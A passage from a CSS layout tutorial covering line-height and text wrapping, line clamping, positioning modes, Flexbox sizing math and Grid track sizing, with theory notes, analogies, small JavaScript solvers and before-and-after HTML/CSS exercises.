- **Strength — System font stacks (`system-ui, -apple-system, "Segoe UI", Roboto, sans-serif`) render in `0 ms` with `0 KB` network cost.** Ideal for dense dashboards and developer tools.
- **Weakness — Truncating critical alerts or labels with `text-overflow: ellipsis` hides information permanently on touch devices.** Users on mobile have no hover tooltip (`title`), so wrap critical text instead of truncating it whenever vertical space allows.

> **Tip**
>
> Add `font-variant-numeric: tabular-nums;` to live counters, timers, price columns, and tables so `"1"` and `"8"` occupy identical horizontal width — otherwise a ticking timer jitters sideways every second!

### Questions

1. Fix Overlapping Heading Lines, 140-Character Wide Paragraphs, and Orphaned Title Words

```text
Scenario: On a `1440px` desktop screen, an article page sets `body { line-height: 22px; }` with no max-width on prose.
Defects:
  1. Multi-line `40px` `<h1>` overlaps itself vertically, and its last word sits alone on line 2.
  2. Paragraphs stretch 145 characters wide across the full monitor, exhausting readers.
  3. Long pasted webhook URLs blow out mobile cards horizontally.
```

#### 1. Baseline: Fixed Pixel `line-height` + Unbounded Prose Width **Overlapping `h1` + 145ch Fatigue**

Inherited `22px` line-height crushes `40px` headings, full-width paragraphs exceed `140ch`, and unbroken URLs overflow mobile screens.

```html
<article class="prose-bad">
    <h1>Designing Idempotent Webhook Consumers at Scale</h1>
    <p>Verify signatures against https://hooks.acme.internal/v2/events/0x9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c before acking.</p>
</article>
<!-- Defects: h1 lines overlap by 18px; paragraph stretches 1380px wide; URL overflows 360px phone -->
```

```css
body {
    font-size: 16px;
    line-height: 22px; /* Inherited as literal 22px by 40px h1! */
}
.prose-bad h1 {
    font-size: 2.5rem;
}
```

#### 2. Optimal: Unitless `line-height` + `65ch` Measure + `text-wrap: balance` + `overflow-wrap: break-word` **Balanced & Readable**

Use unitless `1.65` on prose, tighten headings to `1.15` with `text-wrap: balance`, cap paragraph measure at `65ch` with `text-wrap: pretty`, and guard against long URLs with `overflow-wrap: break-word`.

```html
<article class="prose-clean">
    <h1>Designing Idempotent Webhook Consumers at Scale</h1>
    <p>Verify signatures against https://hooks.acme.internal/v2/events/0x9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c before acking.</p>
</article>
<!-- Result: h1 wraps into two balanced lines at 46px line-height; body capped at 65ch; URL wraps safely on 360px -->
```

```css
.prose-clean {
    line-height: 1.65;
    overflow-wrap: break-word;
}

.prose-clean h1,
.prose-clean h2,
.prose-clean h3 {
    max-inline-size: 26ch;
    line-height: 1.15;
    letter-spacing: -0.02em;
    text-wrap: balance;
}

.prose-clean p,
.prose-clean li {
    max-inline-size: 65ch;
    text-wrap: pretty;
}
/* Optimal reading comfort from 320px phones through 2560px monitors */
```

> **Interactive animation:** `q10-typography-fix`

2. Two-Line Card Title Clamping Without Breaking Fixed-Height Trap

```text
Scenario: Product cards show user-authored titles ranging from 3 words to 35 words. Clamp titles visually at 2 lines with an ellipsis while reserving natural flexible card growth when font sizes zoom.
```

#### 1. Baseline: Fixed `height: 40px; overflow: hidden` **Clips Mid-Glyph on Text Zoom**

Hardcoding pixel `height: 40px` slices letters in half horizontally whenever a user increases browser font size to `20px`!

```html
<h3 class="card-title-fixed"> Kubernetes Multi-Region Ingress Controller With Automatic mTLS Rotation </h3>
<!-- At 125% user font zoom: bottom half of line 2 glyphs sliced off without ellipsis! -->
```

```css
.card-title-fixed {
    height: 40px;
    overflow: hidden;
}
/* Breaks whenever font metrics or user zoom differ from 20px line height */
```

#### 2. Optimal: `-webkit-line-clamp: 2` Without Hardcoded Pixel Height **Zoom-Safe 2-Line Ellipsis**

Line-clamping counts actual rendered **line boxes** regardless of computed `font-size`, appending `…` cleanly at the end of line 2.

```html
<h3 class="card-title-clamp">Kubernetes Multi-Region Ingress Controller With Automatic mTLS Rotation</h3>
<!-- Renders exact 2 lines + trailing "..." at 100%, 150%, and 200% user font zoom -->
```

```css
.card-title-clamp {
    display: -webkit-box;
    -webkit-box-orient: vertical;
    -webkit-line-clamp: 2;
    line-clamp: 2;
    overflow: hidden;
    line-height: 1.35;
}
/* Scales naturally with rem zoom because no pixel height is hardcoded */
```

---

<a id="unit-3"></a>

## Unit 3 — Everyday Layout, Responsiveness & Basic Recap

How normal flow, positioning, Flexbox, CSS Grid, media queries, custom properties, and transitions compose every modern responsive interface.

---

<a id="11-normal-flow-display-and-positioning"></a>

## 11. Normal Flow, Display Modes & Positioning

### Theory

- **`position: static`** `Normal Flow (Default)` <!-- ok -->
- **`position: relative`** `Keeps Space + Anchors Children` <!-- great -->
- **`position: absolute`** `Out of Flow → Nearest Positioned Ancestor` <!-- good -->
- **`sticky` Inside `overflow: hidden` Ancestor** `Breaks Sticking!` <!-- bad -->

Before writing a single line of Flexbox or Grid, understand **Normal Flow** — the resilient default layout algorithm that already stacks blocks vertically and wraps inline text horizontally without overflow.

1. **Outer vs Inner `display` Model:**
   - `block` (`<div>`, `<p>`, `<section>`): breaks onto a new line, stretches to fill available inline width (`100%` of parent), and honors all four `width`/`height`/`margin`/`padding` axes.
   - `inline` (`<span>`, `<a>`, `<code>`): flows along text lines, shrinks to content, **ignores `width` and `height`**, and ignores vertical `margin-top`/`margin-bottom`.
   - `inline-block`: flows inline like words, yet establishes an internal block box that honors `width`, `height`, and vertical padding/margins.
   - `flow-root`: behaves like `block` externally while creating an isolated Block Formatting Context internally (containing floats and child margins).
2. **The Five `position` Modes:**
   - **`static` (Default):** Sits in normal flow; `top`/`right`/`bottom`/`left` (`inset`) and `z-index` have **zero effect** (unless it is a Flex or Grid item, where `z-index` works!).
   - **`relative`:** Remains in normal flow (its original space stays reserved!), can nudge visually relative to itself, and — most importantly — **becomes the containing block anchor for `position: absolute` descendants**.
   - **`absolute`:** Pulled completely **out of normal flow** (siblings collapse into its spot) and positioned relative to the **padding box** of its nearest ancestor whose `position` is not `static` (or that has a `transform`/`filter`/`contain: paint`!). If none exists, it anchors to the initial containing block (`<html>` / root page).
   - **`fixed`:** Pulled out of flow and anchored to the **viewport** so it stays pinned during scrolling — **except** when an ancestor has `transform`, `filter`, `perspective`, or `backdrop-filter`, which hijacks `position: fixed` and traps it inside that ancestor!
   - **`sticky`:** Hybrid of `relative` and `fixed`! Flows normally until scrolling brings it to a threshold (`top: 0`), then sticks **within the bounds of its parent container**, sliding off cleanly when its parent scrolls away.

```text
Example 1: Resolving `position: absolute; top: 8px; right: 8px;` Containing Block

<main>                              (position: static)   <-- skipped
  <article class="card">            (position: relative) <-- ANCHOR FOUND! Badge pins 8px from card's top-right border
    <div class="card-body">         (position: static)   <-- skipped
      <span class="badge">New</span>(position: absolute; inset: 8px 8px auto auto)
    </div>
  </article>
</main>
(If `article.card` forgot `position: relative`, `.badge` would fly all the way to the top-right of the entire page!)
```

> **Analogy** 📌
>
> **Picture it — words on a magnetic whiteboard**
>
> **`static`** tiles snap into the board's ruled tracks one after another. **`relative`** leaves a ghost placeholder tile in the track so nobody takes its seat, even if you slide the visible tile 4px up. **`absolute`** lifts off the track completely and hovering-pins itself to the corner of the nearest framed group box (`position: relative`). **`sticky`** rides up with the list until its head bumps the top rail of its own chapter box, waits there while you read that chapter, and leaves with the chapter's bottom rail.

> **Interactive animation:** `t11-positioning-modes`

```javascript
// Exact CSS absolute-positioning containing-block lookup walk (bottom-up through ancestors)
function findContainingBlock(ancestors) {
    return (
        ancestors.find((a) => a.position !== "static" || a.hasTransform) || {
            name: "initial-containing-block (page root)",
        }
    );
}

const chain = [
    { name: "div.card-body", position: "static" },
    { name: "article.card", position: "relative" },
    { name: "main", position: "static" },
];
console.log(findContainingBlock(chain).name); // article.card
```

- **Strength — `inset: 0` replaces four verbose `top: 0; right: 0; bottom: 0; left: 0;` lines.** Works with partial `auto` values too (`inset: 8px 8px auto auto` pins top-right).
- **Weakness — `position: sticky` silently fails if ANY ancestor between the sticky element and the scroll container sets `overflow: hidden`, `overflow: auto`, or `overflow: scroll`!** Also fails in Flex/Grid rows when the sticky sidebar defaults to `align-self: stretch` (making it already as tall as its parent track so it has zero room to slide!).

> **Interview**
>
> One of the top frontend debugging questions is: *"Why isn't `position: sticky; top: 16px;` sticking?"* Check three culprits in order:
> 1. Did you specify an offset threshold (`top: 16px`)? Without `top`/`bottom`/`left`/`right`, `sticky` acts identically to `relative`.
> 2. Does **any** ancestor have `overflow: hidden` or `overflow: auto` (creating an intermediate scroll container that never scrolls)? Switch decorative clipping from `overflow: hidden` to **`overflow: clip`**, which clips paint without creating a scroll container, keeping `sticky` alive!
> 3. Is the sticky sidebar stretched to `100%` of its Grid/Flex parent's height (`align-self: stretch`)? Add `align-self: start`!

### Questions

1. Fix a Broken `position: sticky` Table-of-Contents Sidebar Inside a Two-Column Grid

```text
Scenario: A documentation layout has `.layout` (2-column Grid) containing `<aside class="toc">` with `position: sticky; top: 24px;` and `<main>` (3000px tall). Wrapper `.page-shell` has `overflow: hidden` to clip a decorative background glow.
Bug: `.toc` scrolls right off the screen and never sticks! Both culprits (`overflow: hidden` on `.page-shell` and Grid `align-self: stretch` on `.toc`) are active. Fix both cleanly.
```

#### 1. Baseline: `overflow: hidden` Wrapper + Stretched Grid Item **Sticky Completely Inert**

`overflow: hidden` traps the scroll context on `.page-shell`, AND `.toc` stretches to `3000px` tall so it already fills its track from top to bottom.

```html
<div class="page-shell-bug">
    <div class="docs-grid">
        <aside class="toc-bug" aria-label="On this page">Topics...</aside>
        <main class="docs-body">Long 3000px article...</main>
    </div>
</div>
<!-- Bug: .toc-bug height === 3000px AND .page-shell-bug blocks window scroll tracking -->
```

```css
.page-shell-bug {
    overflow: hidden; /* Culprit 1: breaks sticky relative to viewport! */
}
.docs-grid {
    display: grid;
    grid-template-columns: 240px minmax(0, 1fr);
}
.toc-bug {
    position: sticky;
    top: 24px; /* Culprit 2: default align-self: stretch makes .toc-bug 3000px tall! */
}
```

#### 2. Optimal: `overflow: clip` on Wrapper + `align-self: start` on Sticky Sidebar **Sticks Cleanly at `top: 24px`**

`overflow: clip` clips overflowing decorative graphics **without** creating a scroll container, and `align-self: start` shrinks `<aside>` to its natural content height so it slides along the `3000px` `<main>` track!

```html
<div class="page-shell-clean">
    <div class="docs-grid">
        <aside class="toc-clean" aria-label="On this page">Topics...</aside>
        <main class="docs-body">Long 3000px article...</main>
    </div>
</div>
<!-- Verified: .toc-clean shrinks to content height (max 100dvh - 48px) and pins at top: 24px during scroll -->
```

```css
.page-shell-clean {
    overflow-x: clip; /* Clips horizontal decorative glow WITHOUT breaking descendant sticky! */
}

.docs-grid {
    display: grid;
    grid-template-columns: 240px minmax(0, 1fr);
    gap: 32px;
}

.toc-clean {
    position: sticky;
    top: 24px;
    align-self: start; /* Shrinks box to natural height so it has room to travel down the track */
    max-block-size: calc(100dvh - 48px);
    overflow-y: auto;
}
/* Result: TOC stays pinned at 24px from viewport top and scrolls internally if taller than screen */
```

> **Interactive animation:** `q11-sticky-debug`

2. Corner Notification Dot Anchored to an Avatar Without Floating Into the Page Header

```text
Scenario: Place a `12x12px` live presence dot (`online`) on the bottom-right corner of a `40x40px` user avatar button, ensuring a `2px` dark cutout ring separates it from the image and assistive tech gets a clear accessible label.
```

#### 1. Baseline: Missing `position: relative` on Parent **Dot Escapes to Page Corner**

Without a positioned ancestor, `position: absolute; bottom: 0; right: 0;` anchors the dot to the viewport/root instead of the avatar.

```html
<button class="avatar-btn-bug" type="button">
    <img src="/avatars/ada.avif" width="40" height="40" alt="Ada Lovelace" />
    <span class="status-dot"></span>
</button>
<!-- Bug: .status-dot flies to bottom-right of entire browser window; screen reader misses "Online" status -->
```

```css
.avatar-btn-bug {
    /* Forgot position: relative! */
    padding: 0;
}
.status-dot {
    position: absolute;
    right: 0;
    bottom: 0;
    width: 12px;
    height: 12px;
}
```

#### 2. Optimal: `position: relative` Anchor + `inset: auto 0 0 auto` + Accessible Status Label **Pinned & Accessible**

Make `.avatar-btn` `position: relative`, anchor `.status-dot` at `inset: auto 0 0 auto` with a `2px` background-colored border ring, and include status in `aria-label`.

```html
<button class="avatar-btn" type="button" aria-label="Ada Lovelace (Online)">
    <img src="/avatars/ada.avif" width="40" height="40" alt="" />
    <span class="status-dot" aria-hidden="true"></span>
</button>
<!-- Positioned anchor: button.avatar-btn; screen reader announces "Ada Lovelace (Online), button" -->
```

```css
.avatar-btn {
    position: relative;
    display: inline-flex;
    padding: 0;
    border: 0;
    border-radius: 50%;
    background: transparent;
}

.avatar-btn img {
    border-radius: 50%;
}

.status-dot {
    position: absolute;
    inset: auto 0 0 auto;
    inline-size: 12px;
    block-size: 12px;
    border-radius: 50%;
    background: #22c55e;
    border: 2px solid #0b0d10; /* Clean cutout ring against avatar edge */
}
```

---

<a id="12-flexbox-one-dimensional-layout"></a>

## 12. Flexbox: One-Dimensional Layout

### Theory

- **Default `flex` Initial Values** `0 1 auto` <!-- ok -->
- **`flex: 1` Shorthand Expansion** `1 1 0%` <!-- great -->
- **Default Flex Item `min-width`** `auto (min-content!)` <!-- bad -->
- **Ellipsis Fix Inside Flex Item** `min-width: 0` <!-- great -->

**Flexbox** (`display: flex`) distributes space and aligns items along **one primary axis at a time** (even when wrapping onto multiple lines, each line distributes its own free space independently — unlike Grid, where columns line up strictly across every row).

1. **Two Perpendicular Axes (`main` vs `cross`):**
   - `flex-direction: row` (default in LTR): **main axis** runs horizontally (`left → right`), **cross axis** runs vertically (`top → bottom`).
   - `flex-direction: column`: **main axis** runs vertically (`top → bottom`), **cross axis** runs horizontally!
   - **`justify-content`** always aligns along the **main axis** (`flex-start`, `center`, `space-between`); **`align-items`** / **`align-self`** always align along the **cross axis** (`stretch` default, `center`, `baseline`).
2. **Exact `flex: <grow> <shrink> <basis>` Distribution Math:**
   - Every flex line starts by summing each item's hypothetical base size (`flex-basis`, falling back to `width`/`height` or content size when `auto`) plus `gap` tracks.
   - **Positive free space (`container > sum(basis)`):** Divided purely in proportion to **`flex-grow`** (`0` by default, meaning items do *not* stretch unless opted in). Notice `flex: 1` expands to `flex: 1 1 0%` (starting from `0%` basis so two `flex: 1` items become **equal width** regardless of text length!), whereas `flex: 1 1 auto` (`flex: auto`) adds equal *leftover* space on top of unequal content widths.
   - **Negative free space (`container < sum(basis)`, overflow):** Subtracted in proportion to **`flex-shrink × flex-basis`** (weighted by basis so a `300px` pane absorbs `1.5×` more shrinkage than a `200px` pane before hitting `0`!).
3. **Auto Margins & `gap`:** Between siblings, `gap: 12px` inserts space *only* between adjacent items (no outer edge cleanup needed). Setting `margin-inline-start: auto` on one navbar item absorbs all remaining positive free space on that side, pushing trailing actions cleanly to the far end.
4. **The #1 Flexbox Production Bug (`min-width: auto` Blowout):** By spec, flex items default to `min-width: auto` (`min-content` size), refusing to shrink narrower than their longest unbroken child or `white-space: nowrap` string! Putting `text-overflow: ellipsis` inside a flex child **fails completely** until you set `min-inline-size: 0` (`min-width: 0`) on the flex item!

```text
Example 1: `flex: 1` (`1 1 0%`) vs `flex-grow: 1` (`1 1 auto`) in a 600px Row

Items: Tab A ("Home" = 60px content), Tab B ("Enterprise Security Settings" = 240px content)

A. `flex: 1` (`grow=1, shrink=1, basis=0%`):
   Start at [0px, 0px] -> free space = 600px -> split 1:1 -> [300px, 300px] (exact equal tabs!)

B. `flex-grow: 1` (`grow=1, shrink=1, basis=auto`):
   Start at [60px, 240px] -> free space = 300px -> split 1:1 (+150px each) -> [210px, 390px] (unequal!)
```

> **Analogy** 🚃
>
> **Picture it — accordion bus seats with luggage**
>
> `flex-basis` is everyone's normal shoulder width. When the bench has extra room, `flex-grow` says who stretches out (`0` = keep compact, `1` = share extra bench equally). When the bench is crowded, `flex-shrink` says who squeezes in — **except** `min-width: auto` means a passenger holding a rigid surfboard (`white-space: nowrap`) refuses to compress below surfboard length unless you tell them `min-width: 0` (*"fold the board"*).

> **Interactive animation:** `t12-flexbox-math`

```javascript
// Exact CSS Flexbox positive free-space (`flex-grow`) & weighted overflow (`flex-shrink * basis`) solver
function flexDistribute(containerPx, items) {
    const basisSum = items.reduce((sum, it) => sum + it.basis, 0);
    const free = containerPx - basisSum;
    if (free >= 0) {
        const growSum = items.reduce((sum, it) => sum + it.grow, 0) || 1;
        return items.map((it) => Number((it.basis + (free * it.grow) / growSum).toFixed(1)));
    }
    // CSS spec: negative space is weighted by (flex-shrink * flex-basis)!
    const weightedSum = items.reduce((sum, it) => sum + it.shrink * it.basis, 0) || 1;
    return items.map((it) => Number((it.basis + (free * (it.shrink * it.basis)) / weightedSum).toFixed(1)));
}

// 600px row: two items with basis 100px, grow 1 and grow 3 -> 400px free split 100 / 300
console.log(JSON.stringify(flexDistribute(600, [
    { basis: 100, grow: 1, shrink: 1 },
    { basis: 100, grow: 3, shrink: 1 },
]))); // [200,400]

// 300px row: basis 200 + 300 = 500 (-200px overflow), equal shrink=1 -> weighted 2:3 -> -80 and -120
console.log(JSON.stringify(flexDistribute(300, [
    { basis: 200, grow: 0, shrink: 1 },
    { basis: 300, grow: 0, shrink: 1 },
]))); // [120,180]
```

- **Strength — Intrinsic wrapping pillbars and navbars.** `display: flex; flex-wrap: wrap; gap: 8px; align-items: center;` lays out variable-width tag chips effortlessly without knowing item counts ahead of time.
- **Weakness — Visual reordering (`order: -1` or `row-reverse`) desynchronizes keyboard Tab order!** Assistive tech and `Tab` always follow **DOM source order**, never CSS `order` — never use `order` to rearrange interactive controls!

> **Warning**
>
> Whenever a flex child containing a long filename or `text-overflow: ellipsis` blows past the right edge of your card instead of truncating, add **`min-width: 0;`** (or `min-inline-size: 0;`) to the flex item wrapping that text — and `flex-shrink: 0;` to any sibling icon or action button so the icon doesn't get crushed to `0px`!

### Questions

1. Fix the Classic Flexbox Ellipsis Blowout Bug in a File-Attachment Row

```text
Scenario: A 320px chat message card shows `[20px SVG Icon] [Long Filename with ellipsis] [Download Button]`.
Bug: Long filename `"production-heap-snapshot-2026-12-11-eu-west-1a.heapsnapshot"` refuses to truncate with `...`, crushes the SVG icon to 4px wide, and pushes the Download button off the card!
Fix both defects cleanly.
```

#### 1. Baseline: Default `min-width: auto` + Unprotected Icon **Card Overflow + Crushed Icon**

`.file-meta` defaults to `min-width: auto` (refusing to shrink below the `nowrap` filename), while `<svg>` defaults to `flex-shrink: 1` and gets squashed!

```html
<div class="file-row-bug">
    <svg class="file-icon-bug" width="20" height="20" viewBox="0 0 24 24" aria-hidden="true">
        <rect x="4" y="2" width="16" height="20" rx="2" />
    </svg>
    <div class="file-meta-bug">
        <span class="file-name">production-heap-snapshot-2026-12-11-eu-west-1a.heapsnapshot</span>
    </div>
    <button type="button">Download</button>
</div>
<!-- Rendered in 320px container: row blows out to 512px wide; SVG squashed! -->
```

```css
.file-row-bug {
    display: flex;
    align-items: center;
    gap: 10px;
    max-width: 320px;
}
.file-meta-bug {
    flex: 1; /* Forgot min-width: 0! */
}
.file-name {
    display: block;
    white-space: nowrap;
    overflow: hidden;
    text-overflow: ellipsis; /* Never triggers because parent .file-meta-bug never shrinks! */
}
```

#### 2. Optimal: `min-inline-size: 0` on Text Flex Item + `flex-shrink: 0` on Icon & Action **Crisp Ellipsis + Intact Icon**

Unlock shrinkage below `min-content` on `.file-meta` with `min-inline-size: 0`, and lock the fixed icon and button at `flex-shrink: 0`.

```html
<div class="file-row">
    <svg class="file-icon" width="20" height="20" viewBox="0 0 24 24" aria-hidden="true">
        <rect x="4" y="2" width="16" height="20" rx="2" />
    </svg>
    <div class="file-meta">
        <span class="file-name">production-heap-snapshot-2026-12-11-eu-west-1a.heapsnapshot</span>
    </div>
    <button class="file-btn" type="button">Download</button>
</div>
<!-- Rendered in 320px container: exact 320px total width; 20px icon; filename truncates cleanly with "..." -->
```

```css
.file-row {
    display: flex;
    align-items: center;
    gap: 10px;
    max-inline-size: 320px;
    padding: 10px 12px;
}

.file-icon,
.file-btn {
    flex-shrink: 0; /* Never crush fixed iconography or CTA buttons */
}

.file-meta {
    flex: 1;
    min-inline-size: 0; /* Unlocks shrinking below nowrap min-content width! */
}

.file-name {
    display: block;
    white-space: nowrap;
    overflow: hidden;
    text-overflow: ellipsis;
}
```

> **Interactive animation:** `q12-flex-min-width-zero`

2. Card Footer Pinned to Bottom Across Unequal-Height Flex Cards (`margin-block-start: auto`)

```text
Scenario: Three pricing cards sit side by side in a row. Card 1 has 2 bullet features, Card 2 has 6 bullet features, Card 3 has 3.
Requirement: All three cards must stretch to match the tallest card's height, AND every card's "Subscribe" button must align flush along the bottom edge.
```

#### 1. Baseline: Block Card Interior **Ragged Floating CTA Buttons**

Outer cards stretch equally via Flex `align-items: stretch`, but inside each card the CTA button hugs the short bullet list halfway up the card.

```html
<article class="plan-card-ragged">
    <h3>Starter</h3>
    <ul><li>1 cluster</li><li>Community support</li></ul>
    <button type="button">Subscribe</button>
</article>
<!-- Visual defect: Starter button floats 96px higher than Enterprise button next door -->
```

```css
.plan-card-ragged {
    padding: 20px;
}
/* Button sits immediately below 2-item list leaving awkward empty void underneath */
```

#### 2. Optimal: Column Flex Card + `margin-block-start: auto` on CTA **Flush Bottom Alignment**

Make `.plan-card` a vertical flex column (`display: flex; flex-direction: column;`). Giving the footer/button `margin-block-start: auto` absorbs 100% of remaining vertical space above the button!

```html
<article class="plan-card">
    <h3>Starter</h3>
    <ul><li>1 cluster</li><li>Community support</li></ul>
    <button class="plan-cta" type="button">Subscribe</button>
</article>
<!-- Visual result: all 3 Subscribe buttons line up on an exact shared horizontal baseline -->
```

```css
.plan-card {
    display: flex;
    flex-direction: column;
    gap: 12px;
    padding: 20px;
}

.plan-cta {
    margin-block-start: auto; /* Absorbs all spare vertical height above CTA */
}
```

---

<a id="13-css-grid-two-dimensional-layout"></a>

## 13. CSS Grid: Two-Dimensional Layout

### Theory

- **Flexible Track Unit** `1fr (minmax(auto, 1fr))` <!-- ok -->
- **Blowout-Safe Track** `minmax(0, 1fr)` <!-- great -->
- **`auto-fit` Empty Tracks** `Collapse to 0px` <!-- great -->
- **`auto-fill` Empty Tracks** `Keep Empty Slots` <!-- good -->

While Flexbox is **content-out** along one line at a time, **CSS Grid** (`display: grid`) is **layout-in** across **two simultaneous dimensions** (rows *and* columns): a column resize on row 1 stays locked in alignment with row 20 automatically.

1. **Explicit vs Implicit Grid:**
   - `grid-template-columns` and `grid-template-rows` define the **explicit grid** (e.g., `grid-template-columns: 260px minmax(0, 1fr)`).
   - Whenever more child items arrive than explicit cells exist, Grid generates **implicit rows/columns** automatically, sized by `grid-auto-rows` (e.g., `minmax(120px, auto)`) and placed according to `grid-auto-flow` (`row` default, `column`, or `row dense`).
2. **How `fr` Works — and the `1fr` vs `minmax(0, 1fr)` Trap:**
   - `1fr` claims one share of leftover container space *after* fixed/`px`/`rem`/`auto` tracks and `gap` gutters are subtracted.
   - **Subtle spec detail:** Plain `1fr` is shorthand for **`minmax(auto, 1fr)`**, NOT `minmax(0, 1fr)`! Putting a wide `<pre>` code block or `<table`> inside a `1fr` column blows the column past `100%` viewport width unless you write **`minmax(0, 1fr)`** (or set `min-width: 0` on the grid item)!
3. **Zero-Media-Query Responsive Grids (`repeat(auto-fit, minmax(min(100%, 240px), 1fr))`):**
   - Wrapping `min(100%, 240px)` inside `minmax()` prevents horizontal overflow when a tiny `280px` viewport (or `200%` zoomed window) is narrower than `240px`!
   - **`auto-fill` vs `auto-fit`:** When `4` tracks of `220px` fit inside a `960px` container (`16px` gap) but you only have **`2` cards**:
     - `auto-fill` keeps all `4` tracks (`228px` each), leaving `2` empty phantom slots on the right.
     - `auto-fit` collapses the `2` empty tracks to `0px`, letting your `2` real cards stretch cleanly to `472px` each!
4. **Line Placement, `grid-template-areas` & Single-Cell Layering:**
   - Grid lines are `1`-indexed (`1` to `N + 1`, or `-1` for the far end of the explicit grid: `grid-column: 1 / -1` spans full width).
   - Placing two children into the **same grid cell** (`grid-area: 1 / 1`) stacks a text caption cleanly over a hero `<picture>` **without `position: absolute`**, so the tallest child naturally dictates container height!

```text
Example 1: `auto-fill` vs `auto-fit` in a 960px Container (gap = 16px, min = 220px, only 2 cards present)

Max columns that fit: floor((960 + 16) / (220 + 16)) = floor(976 / 236) = 4 columns

1. repeat(auto-fill, minmax(220px, 1fr)):
   [ Card 1: 228px ] [16] [ Card 2: 228px ] [16] [ empty: 228px ] [16] [ empty: 228px ]

2. repeat(auto-fit, minmax(220px, 1fr)):
   Empty tracks 3 & 4 collapse to 0px!
   [          Card 1: 472px          ] [16] [          Card 2: 472px          ]
```

> **Analogy** 🏙️
>
> **Picture it — city street grid vs parade line**
>
> Flexbox is a **parade line**: floats march one behind another and wrap onto the next street however wide each float happens to be. CSS Grid is **Manhattan's numbered avenues and streets**: before a single building moves in, avenues `1` through `5` are surveyed straight down the entire island so every block lines up both north-south and east-west.

> **Interactive animation:** `t13-grid-autofit`

```javascript
// Exact CSS Grid `repeat(auto-fill | auto-fit, minmax(minTrackPx, 1fr))` track solver
function solveAutoGrid(containerPx, gapPx, minTrackPx, itemCount, mode) {
    const maxCols = Math.max(1, Math.floor((containerPx + gapPx) / (minTrackPx + gapPx)));
    const activeCols = mode === "auto-fit" ? Math.min(maxCols, Math.max(1, itemCount)) : maxCols;
    const totalGaps = (activeCols - 1) * gapPx;
    const trackWidth = Number(((containerPx - totalGaps) / activeCols).toFixed(1));
    return { cols: activeCols, trackWidth };
}

// 960px container, 16px gap, 220px minimum, with 2 items:
console.log(JSON.stringify(solveAutoGrid(960, 16, 220, 2, "auto-fill"))); // {"cols":4,"trackWidth":228}
console.log(JSON.stringify(solveAutoGrid(960, 16, 220, 2, "auto-fit")));  // {"cols":2,"trackWidth":472}
```

- **Strength — Overlap hero banners without `position: absolute` height collapse.** Assigning `<picture>` and `.hero-overlay` both to `grid-area: 1 / 1` lets long zoomed headline text expand the hero naturally instead of spilling outside an absolutely positioned box!
- **Weakness — `1fr` expands when wide `<pre>` blocks live inside it.** Always write `grid-template-columns: 260px minmax(0, 1fr)` for sidebar + code/article shells so horizontal code scrollbars stay trapped inside `<pre>`.

> **Tip**
>
> Use `grid-template-areas` for high-level application shells (`"header header" "nav main" "footer footer"`): a single `@media` override on `grid-template-areas` can reorganize an entire 4-panel dashboard from mobile stack to desktop split without touching a single child selector!

### Questions

1. Intrinsic Zero-Media-Query Card Grid Safe Down to `240px` Viewports

```text
Scenario: Build a responsive dashboard metric grid where cards are at least `240px` wide, expand to fill rows evenly, and NEVER cause horizontal overflow even on a `260px` split-screen or `200%` zoomed mobile viewport (`240px + 32px padding > 260px`!).
```

#### 1. Baseline: Raw `minmax(240px, 1fr)` **Overflows Narrow `< 272px` Screens**

When the container's inner width drops to `220px` (a `260px` viewport minus `40px` padding), `minmax(240px, 1fr)` forces the single column to stay `240px` wide, overflowing horizontally by `20px`!

```html
<div class="metrics-grid-bug">
    <article class="metric-card">RPS: 14,820</article>
    <article class="metric-card">P99: 38 ms</article>
</div>
<!-- At 220px container width: card stays 240px -> 20px horizontal scrollbar! -->
```

```css
.metrics-grid-bug {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(240px, 1fr));
    gap: 16px;
}
/* Overflows any container narrower than 240px! */
```

#### 2. Optimal: `minmax(min(100%, 240px), 1fr)` Intrinsic Floor **Zero Overflow at Every Width**

Wrapping `min(100%, 240px)` sets the track floor to `240px` on normal screens and seamlessly lowers the floor to `100%` whenever the container itself is narrower than `240px`!

```html
<div class="metrics-grid">
    <article class="metric-card">RPS: 14,820</article>
    <article class="metric-card">P99: 38 ms</article>
</div>
<!-- At 1200px -> columns expand cleanly; at 220px -> 1 column of 220px (0px overflow!) -->
```

```css
.metrics-grid {
    display: grid;
    grid-template-columns: repeat(auto-fit, minmax(min(100%, 240px), 1fr));
    gap: 1rem;
}
/* Works from 180px split-panes up to 4K monitors with zero @media queries */
```

> **Interactive animation:** `q13-intrinsic-grid`

2. Fix a Sidebar + `<pre>` Code Column Layout Blowing Past `100%` Width (`1fr` vs `minmax(0, 1fr)`)

```text
Scenario: A documentation page uses `grid-template-columns: 260px 1fr`. Inside `<main>` sits a `<pre>` with a 140-character log line and `overflow-x: auto`.
Bug: Instead of `<pre>` scrolling internally, `<main>` expands to `1180px` wide and pushes the whole page horizontally! Fix the Grid track definition.
```

#### 1. Baseline: `260px 1fr` (`minmax(auto, 1fr)`) **`<pre>` Expands Entire Grid Column**

Because `1fr` means `minmax(auto, 1fr)`, the column's minimum width becomes `<pre>`'s `1180px` unbreakable `min-content` width, so `<pre>` never hits an upper bound to trigger `overflow-x: auto`!

```html
<div class="doc-layout-bug">
    <aside>Sidebar</aside>
    <main>
        <pre><code>2026-12-11T12:00:00Z INFO cluster.ingress controller_reconcile_duration_ms=4.18 shard=eu-central-1a</code></pre>
    </main>
</div>
<!-- Bug: <main> expands to 1180px; <pre> scrollbar never activates; whole window scrolls sideways -->
```

```css
.doc-layout-bug {
    display: grid;
    grid-template-columns: 260px 1fr; /* 1fr === minmax(auto, 1fr) -> blowout! */
    gap: 24px;
}
.doc-layout-bug pre {
    overflow-x: auto;
}
```

#### 2. Optimal: `260px minmax(0, 1fr)` **Column Clamped + `<pre>` Scrolls Internally**

Replacing `1fr` with `minmax(0, 1fr)` clamps the column floor at `0px`, capping `<main>` to the exact remaining viewport width so `<pre>`'s `overflow-x: auto` engages immediately.

```html
<div class="doc-layout">
    <aside>Sidebar</aside>
    <main>
        <pre><code>2026-12-11T12:00:00Z INFO cluster.ingress controller_reconcile_duration_ms=4.18 shard=eu-central-1a</code></pre>
    </main>
</div>
<!-- Verified: <main> locked to exact container width minus 284px; <pre> scrolls cleanly inside its box -->
```

```css
.doc-layout {
    display: grid;
    grid-template-columns: 260px minmax(0, 1fr);
    gap: 24px;
}

.doc-layout pre {
    max-inline-size: 100%;
    overflow-x: auto;
}
```

---

<a id="14-responsive-design-and-media-queries"></a>

## 14. Responsive Design & Media Queries

### Theory

